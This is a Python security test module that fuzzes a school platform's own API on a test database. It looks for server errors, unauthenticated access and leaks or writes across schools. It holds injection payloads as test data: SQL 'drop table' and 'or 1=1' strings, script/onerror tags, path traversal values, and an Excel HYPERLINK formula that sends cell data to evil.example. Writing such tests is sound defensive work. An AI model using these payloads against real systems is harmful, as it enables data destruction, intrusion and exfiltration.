"""The attack test of module 14 (task 14.3, first round, PDF 9.6): every call of every module that is in this copy, found by itself in /openapi.json.

Each call is made by nobody, by the people of one school (student, teacher, parent, office) and by UAvatar's admin, with the ids of ANOTHER school, with ids that do
not exist, and with broken, empty, huge and hostile input: SQL, a script, a formula for Excel, a path, a NUL byte, tricks of Unicode. What it looks for:

  mistake    the service answered 500: hostile input broke it
  open       a call answered without a sign-in, though it does not say x-open
  leak       an answer to the people of one school holds an id, U Avatar ID, e-mail or name of the other school
  wall       a row of the other school changed while only the first school's people called
  html       an answer that a browser would run as a page (text/html), with input in it
  slow       a call took more than SLOW seconds

Only our own programs on this PC are attacked, in the test database. A module that comes later is attacked without a change here.
`python -m school test safety` runs the quick round; SCHOOL_ATTACK=full runs every person with every hostile value (python -m school.modules.safety attack --full).
"""
from __future__ import annotations

import json
import os
import re
import time
import uuid
from dataclasses import dataclass, field
from typing import Any
from urllib.parse import quote

import psycopg
from fastapi.testclient import TestClient

from school import db

ZERO = str(uuid.UUID(int=0))
SLOW = 5.0
HOSTILE = {
    "sql": "x'); drop table core.person; --",
    "sql_or": "' or '1'='1' --",
    "script": "<script>alert(1)</script><img src=x onerror=alert(1)>",
    "formula": '=HYPERLINK("http://evil.example/?"&A1,"open")',
    "path": "../../../../../Windows/win.ini",
    "nul": "a\x00b",
    "unicode": "\u202eevil\u200b\ufeff\U0001f600\uff21\u0301",
    "empty": "",
    "spaces": "   ",
}
QUICK = ("sql", "script", "nul", "unicode", "path", "formula")
OWN_QUICK = ("nul", "sql", "script")  # the quick round sends these with the caller's own ids; the full round every value
LONG = "x" * 300_000  # below the 1 MB of a call, far above every sensible field
PEOPLE_QUICK = ("student1@haifa", "teacher@haifa", "parent@haifa", "admin@haifa")
PEOPLE_FULL = PEOPLE_QUICK + ("teacher2@haifa", "principal@haifa", "trustee@haifa", "student12@haifa")
UAVATAR = "platform@uavatar"


def full() -> bool:
    return os.environ.get("SCHOOL_ATTACK", "") == "full"


@dataclass(frozen=True)
class Finding:
    kind: str  # mistake, open, leak, wall, html, slow
    module: str
    call: str  # "POST /pattern/notices"
    who: str
    how: str  # which input: "other school's ids", "hostile sql", ...
    said: str = ""  # the first words of the answer

    @property
    def key(self) -> tuple[str, str]:
        if self.kind == "mistake" and self.how.endswith("hostile nul"):  # one fault of the core, wherever it shows: see NUL in school/modules/safety/tests/test_attack.py
            return ("mistake", "a NUL byte in a text")
        return (self.kind, self.call)


@dataclass
class Other:
    """What belongs to the other school: the ids to send, and what must never come back."""
    school_id: str
    ids: dict[str, list[str]] = field(default_factory=dict)  # table -> ids
    marks: set[str] = field(default_factory=set)


def other_school(name: str = "bergen") -> Other:
    """Read with the owner's connection: every id, U Avatar ID and e-mail of that school."""
    with db.pool().connection() as c:
        school = c.execute("select id::text as id, uid, name from core.school where name ilike %s", (f"{name}%",)).fetchone()
        o = Other(school["id"], marks={school["id"], school["uid"], school["name"], f"@{name}.example"})
        for t in tables_with_school(c):
            rows = c.execute(f"select * from {t} where school_id = %s limit 20", (school["id"],)).fetchall()  # noqa: S608 - names from the catalogue
            o.ids[t] = [str(r["id"]) for r in rows if "id" in r]
            for r in rows:
                o.marks |= {str(v) for k, v in r.items() if v and (k == "id" or k == "uid" or k == "email" or k.endswith("_id")) and k != "school_id" and len(str(v)) >= 8}
                o.marks |= {str(v) for k, v in r.items() if k == "id" and v}
    o.marks.discard("")
    return o


def tables_with_school(c: psycopg.Connection) -> list[str]:
    return [r["t"] for r in c.execute("""select table_schema || '.' || table_name as t from information_schema.columns
                                          where column_name = 'school_id' and table_schema not in ('pg_catalog', 'information_schema') order by 1""").fetchall()]


def fingerprint(school_id: str) -> dict[str, str]:
    """A hash of every row of one school, table by table: a change anywhere shows."""
    with db.pool().connection() as c:
        return {t: c.execute(f"select count(*)::text || ':' || coalesce(md5(string_agg(x::text, '|' order by x::text)), '') as h from {t} x where school_id = %s",  # noqa: S608
                             (school_id,)).fetchone()["h"] for t in tables_with_school(c)}


# ---- the calls

@dataclass
class Call:
    method: str
    path: str
    module: str
    open: bool
    op: dict

    @property
    def name(self) -> str:
        return f"{self.method} {self.path}"


def calls(client: TestClient) -> list[Call]:
    """Every call of every module, from the service's own description (/openapi.json is there in practice mode)."""
    spec = client.get("/openapi.json").json()
    found = []
    for path, methods in spec["paths"].items():
        for method, op in methods.items():
            if method in ("get", "post", "put", "patch", "delete"):
                found.append(Call(method.upper(), path, path.split("/")[1], bool(op.get("x-open")) or path == "/health", op))
    return found


class Builder:
    """Values for every parameter and every field of a body, from the schema: ids of the other school, an id that does not exist, or a hostile text."""

    def __init__(self, spec: dict, other: Other, ids: str, text: str) -> None:
        self.spec, self.other, self.ids, self.text = spec, other, ids, text  # ids: "zero" (none exists) or "pool" (from the ids of `other`)
        self.sent: set[str] = set()

    def an_id(self, hint: str) -> str:
        if self.ids == "zero":
            return ZERO
        word = re.sub(r"[^a-z]", "", hint.lower()).rstrip("s")
        table = next((t for t in self.other.ids if self.other.ids[t] and t.split(".")[1].startswith(word[:5])), None) if word else None
        table = table or next((t for t in ("core.person", "core.session", "core.class", "core.lesson") if self.other.ids.get(t)), None)
        value = self.other.ids[table][0] if table else ZERO
        self.sent.add(value)
        return value

    def resolve(self, schema: dict) -> dict:
        while "$ref" in schema:
            schema = self.spec["components"]["schemas"][schema["$ref"].split("/")[-1]]
        return schema

    def value(self, schema: dict, hint: str, depth: int = 0) -> Any:
        schema = self.resolve(schema)
        for one in ("anyOf", "oneOf", "allOf"):
            if one in schema:
                choices = [s for s in schema[one] if self.resolve(s).get("type") != "null"] or schema[one]
                return self.value(choices[0], hint, depth)
        kind = schema.get("type")
        if "enum" in schema:
            return schema["enum"][0] if self.text == "plain" else self.text_value(schema)
        if "const" in schema:
            return schema["const"]
        if kind == "object" or "properties" in schema:
            if depth > 4:
                return {}
            return {k: self.value(v, k, depth + 1) for k, v in schema.get("properties", {}).items()}
        if kind == "array":
            return [self.value(schema.get("items", {}), hint, depth + 1)]
        if kind == "integer":
            return {"plain": 1, "huge": 2**63}.get(self.text, -1)
        if kind == "number":
            return {"plain": 1.0, "huge": 1e308}.get(self.text, -1.5)
        if kind == "boolean":
            return True
        if schema.get("format") == "uuid":
            return self.an_id(hint)
        if schema.get("format") in ("date", "date-time"):
            return "2026-12-27" if self.text == "plain" else self.text_value(schema)
        return self.text_value(schema)

    def text_value(self, schema: dict) -> str:
        if self.text == "plain":
            return "Practice text"
        if self.text == "long":
            return LONG
        return HOSTILE.get(self.text, "Practice text")

    def request(self, call: Call) -> dict:
        path, query = call.path, {}
        for p in call.op.get("parameters", []):
            schema = self.resolve(p.get("schema", {}))
            v = self.value(schema, p["name"] if p["in"] != "path" else _before(call.path, p["name"]))
            if p["in"] == "path":
                path = path.replace("{%s}" % p["name"], quote(str(v), safe="") or "x")
            elif p["in"] == "query":
                query[p["name"]] = v if not isinstance(v, (dict, list)) else json.dumps(v)
        out: dict[str, Any] = {"params": query}
        body = call.op.get("requestBody", {}).get("content", {})
        if "application/json" in body:
            out["json"] = self.value(body["application/json"].get("schema", {}), "body")
        elif "multipart/form-data" in body:
            fields = self.value(body["multipart/form-data"].get("schema", {}), "form")
            files, data = {}, {}
            for k, v in (fields or {}).items():
                if isinstance(v, list) or k in ("file", "files", "picture", "pictures"):
                    name = {"path": "../../../evil.pdf", "script": "<script>x</script>.pdf", "nul": "a\x00.pdf"}.get(self.text, "practice.pdf")
                    files[k] = (name, b"%PDF-1.4 practice " + self.text.encode(), "application/pdf")
                else:
                    data[k] = str(v)
            out["files"], out["data"] = files or {"files": ("practice.txt", b"practice", "text/plain")}, data
        return {"path": path, **out}


def _before(path: str, name: str) -> str:
    """The word before {name} in the address names the table: /classroom/sessions/{id} -> sessions."""
    parts = path.split("/")
    i = parts.index("{%s}" % name)
    return parts[i - 1] if i > 0 else name


# ---- one run

@dataclass
class Report:
    findings: list[Finding] = field(default_factory=list)
    calls: int = 0
    seconds: float = 0.0
    routes: int = 0
    modules: set[str] = field(default_factory=set)

    def add(self, f: Finding) -> None:
        if (f.kind, f.call) not in {(x.kind, x.call) for x in self.findings}:
            self.findings.append(f)


def _said(answer) -> str:
    try:
        return str(answer.json().get("code") or answer.json().get("say", ""))[:60]
    except Exception:  # noqa: BLE001
        return answer.text[:60]


def attempt(client: TestClient, report: Report, call: Call, who: str | None, how: str, b: Builder, other: Other | None) -> None:
    try:
        r = b.request(call)
    except Exception as e:  # noqa: BLE001 - a schema that this test does not understand yet
        report.add(Finding("untested", call.module, call.name, who or "nobody", how, f"{type(e).__name__}: {e}"[:80]))
        return
    headers = {"X-Stand-In": who} if who else {}
    started = time.monotonic()
    try:
        answer = client.request(call.method, r["path"], params=r["params"], headers=headers, json=r.get("json"), files=r.get("files"), data=r.get("data"), timeout=30)
    except Exception as e:  # noqa: BLE001 - the address itself could not be sent (a NUL byte in a path): that is the client, not the service
        report.add(Finding("untested", call.module, call.name, who or "nobody", how, f"{type(e).__name__}"[:80]))
        return
    took = time.monotonic() - started
    report.calls += 1
    person = who or "nobody"
    if answer.status_code >= 500:
        report.add(Finding("mistake", call.module, call.name, person, how, _said(answer)))
    if who is None and not call.open and answer.status_code != 401 and not (answer.status_code in (404, 405) and _said(answer) == "no_call"):  # no such address: nothing was reached
        report.add(Finding("open", call.module, call.name, person, how, f"{answer.status_code} {_said(answer)}"))
    kind = answer.headers.get("content-type", "")
    if "text/html" in kind:
        report.add(Finding("html", call.module, call.name, person, how, kind))
    if took > SLOW:
        report.add(Finding("slow", call.module, call.name, person, how, f"{took:.1f} s"))
    if other is not None:
        body = answer.content.decode("utf-8", errors="replace")
        leaked = [m for m in other.marks - b.sent if m in body]
        if leaked:
            report.add(Finding("leak", call.module, call.name, person, how, f"{len(leaked)} marks of the other school, e.g. {leaked[0][:12]}..."))


def run(client: TestClient, heavy: bool | None = None) -> Report:
    """The whole attack. The people of one school first, with a fingerprint of the other school around them; then UAvatar's admin, who may see every school.
    Hostile input goes with ids that do not exist, with the other school's ids, and with the caller's own ids: only these reach the database behind the rights."""
    heavy = full() if heavy is None else heavy
    report, started = Report(), time.monotonic()
    spec = client.get("/openapi.json").json()
    found = calls(client)
    report.routes, report.modules = len(found), {c.module for c in found}
    other, own = other_school("bergen"), other_school("haifa")
    texts = list(HOSTILE) + ["long", "huge"] if heavy else list(QUICK)
    people = PEOPLE_FULL if heavy else PEOPLE_QUICK
    for i, call in enumerate(found):  # nobody, with input that looks right and with hostile input
        attempt(client, report, call, None, "plain input", Builder(spec, other, "pool", "plain"), other)  # nobody may see anything of a school
        attempt(client, report, call, None, f"hostile {texts[i % len(texts)]}", Builder(spec, other, "zero", texts[i % len(texts)]), other)
        if call.open and not heavy:  # a call for everybody (the sign-in) does not ask who it is: the quick round tries it as nobody only
            for text in OWN_QUICK:
                attempt(client, report, call, None, f"hostile {text}", Builder(spec, own, "pool", text), other)
    before = fingerprint(other.school_id)
    for i, call in enumerate(found):
        for j, who in enumerate(people if heavy or not call.open else ()):
            attempt(client, report, call, who, "other school's ids", Builder(spec, other, "pool", "plain"), other)
            attempt(client, report, call, who, f"hostile {texts[(i + j) % len(texts)]}", Builder(spec, other, "zero", texts[(i + j) % len(texts)]), other)
            for text in (texts if heavy else OWN_QUICK):  # with the caller's own ids: only these reach the database behind the rights
                attempt(client, report, call, who, f"own ids, hostile {text}", Builder(spec, own, "pool", text), other)
                if heavy:
                    attempt(client, report, call, who, f"hostile {text}", Builder(spec, other, "zero", text), other)
                    attempt(client, report, call, who, f"other school's ids, hostile {text}", Builder(spec, other, "pool", text), other)
    after = fingerprint(other.school_id)
    for table in sorted(set(before) | set(after)):
        if before.get(table) != after.get(table):
            report.add(Finding("wall", table.split(".")[0], table, "the people of the first school", "all calls", "rows of the other school changed"))
    for i, call in enumerate(found):  # UAvatar's admin: hostile input must not break anything either
        for text in (texts if heavy else [texts[i % len(texts)]] if not call.open else []):
            attempt(client, report, call, UAVATAR, f"hostile {text}", Builder(spec, other, "zero", text), None)
            attempt(client, report, call, UAVATAR, f"a school's ids, hostile {text}", Builder(spec, own, "pool", text), None)
    for call in found:  # a body larger than the service takes: refused at the door
        if "application/json" in call.op.get("requestBody", {}).get("content", {}):
            path = Builder(spec, other, "zero", "plain").request(call)["path"]
            answer = client.request(call.method, path, headers={"X-Stand-In": "admin@haifa", "Content-Type": "application/json"},
                                    content=b'{"x": "' + b"x" * (1024 * 1024 + 10) + b'"}')
            report.calls += 1
            if answer.status_code != 413:
                report.add(Finding("mistake" if answer.status_code >= 500 else "huge", call.module, call.name, "admin@haifa", "a body of more than 1 MB", f"{answer.status_code}"))
    report.seconds = time.monotonic() - started
    return report


def text(report: Report) -> str:
    lines = [f"{report.routes} calls of {len(report.modules)} parts ({', '.join(sorted(report.modules))}), {report.calls} attempts in {report.seconds:.0f} s"] if report.calls else []
    for f in sorted(report.findings, key=lambda f: (f.module, f.kind, f.call)):
        lines.append(f"  {f.kind:9} {f.call:55} {f.who:16} {f.how:40} {f.said}")
    return "\n".join(lines)
